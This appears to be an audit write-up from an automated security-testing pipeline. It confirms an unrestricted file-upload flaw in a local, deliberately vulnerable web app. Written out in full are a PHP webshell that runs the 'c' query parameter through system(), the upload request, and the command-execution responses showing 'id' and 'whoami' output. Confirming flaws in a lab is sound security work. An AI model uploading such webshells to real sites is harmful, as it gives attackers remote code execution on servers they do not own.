# H4 Independent Audit — unrestricted file upload / PHP webshell

**Hypothesis:** The file upload form at `vulnerabilities/upload/` saves the uploaded file using the client-supplied filename with no type/content validation, allowing a PHP webshell to be uploaded and executed.

**Class:** file-upload  
**Location:** `vulnerabilities/upload/`  
**Auditor method:** independent-subagent (no verifier evidence consulted)  
**Base URL:** http://localhost:4280  
**Auth:** admin / password, security level **low**

## Independent success criterion

1. Upload a PHP file whose **filename and content marker are unique to this audit**.
2. Observe a server message confirming the file was stored under a web-reachable path using that client-supplied name.
3. GET the stored path and observe the marker (proves PHP execution, not static storage alone).
4. Optionally pass a command parameter and observe OS command output (proves RCE webshell, not mere script echo).

## Reproduction

### 1. Session

- GET `/login.php`, extract `user_token`.
- POST login: `username=admin`, `password=password`, `Login=Login`, `user_token=…`
- Confirmed session: index shows `Username: admin`, `Security Level: low`.

### 2. Form surface (GET `/vulnerabilities/upload/`)

```html
<form enctype="multipart/form-data" action="#" method="POST">
<input type="hidden" name="MAX_FILE_SIZE" value="100000" />
Choose an image to upload:<br /><br />
<input name="uploaded" type="file" /><br />
<input type="submit" name="Upload" value="Upload" />
</form>
```

No client-side type restriction beyond UI text ("image"); field accepts arbitrary multipart body.

### 3. Payload (auditor-owned)

- **Filename:** `audit_indep_shell_h4_1785770800.php`
- **Marker:** `AUDIT_H4_INDEP_1785770800_7f3a9c`
- **Body:**

```php
<?php
echo "MARKER_START:AUDIT_H4_INDEP_1785770800_7f3a9c:MARKER_END";
if (isset($_GET['c'])) { echo "CMD:"; system($_GET['c']); }
?>
```

### 4. Upload request

```http
POST /vulnerabilities/upload/ HTTP/1.1
Host: localhost:4280
Cookie: PHPSESSID=…; security=low
Content-Type: multipart/form-data

MAX_FILE_SIZE=100000
uploaded=@audit_indep_shell_h4_1785770800.php;type=application/x-php
Upload=Upload
```

### 5. Upload response (observed)

HTTP 200. Page body included:

```text
<pre>../../hackable/uploads/audit_indep_shell_h4_1785770800.php succesfully uploaded!</pre>
```

The server accepted a `.php` file and retained the client-supplied filename.

### 6. Execution — marker only

```http
GET /hackable/uploads/audit_indep_shell_h4_1785770800.php HTTP/1.1
```

**Response:** HTTP 200, `Content-Type: text/html; charset=UTF-8`

```text
MARKER_START:AUDIT_H4_INDEP_1785770800_7f3a9c:MARKER_END
```

PHP was interpreted server-side; marker proves code execution under the web server.

### 7. Execution — OS command

```http
GET /hackable/uploads/audit_indep_shell_h4_1785770800.php?c=id
```

**Response body:**

```text
MARKER_START:AUDIT_H4_INDEP_1785770800_7f3a9c:MARKER_ENDCMD:uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

```http
GET /hackable/uploads/audit_indep_shell_h4_1785770800.php?c=whoami
```

```text
…CMD:www-data
```

## Verdict

**audited-confirmed.** Independent re-test reproduced unrestricted upload of a client-named `.php` webshell to `hackable/uploads/`, with subsequent remote code execution as `www-data`. No type/content validation blocked the upload at security level low.

## Notes

- Unique auditor filename and marker; not taken from verifier evidence.
- Only `localhost:4280` was contacted.
- Did not read `H4.md` (verifier evidence) or lesson help/source popups for exploit steps.
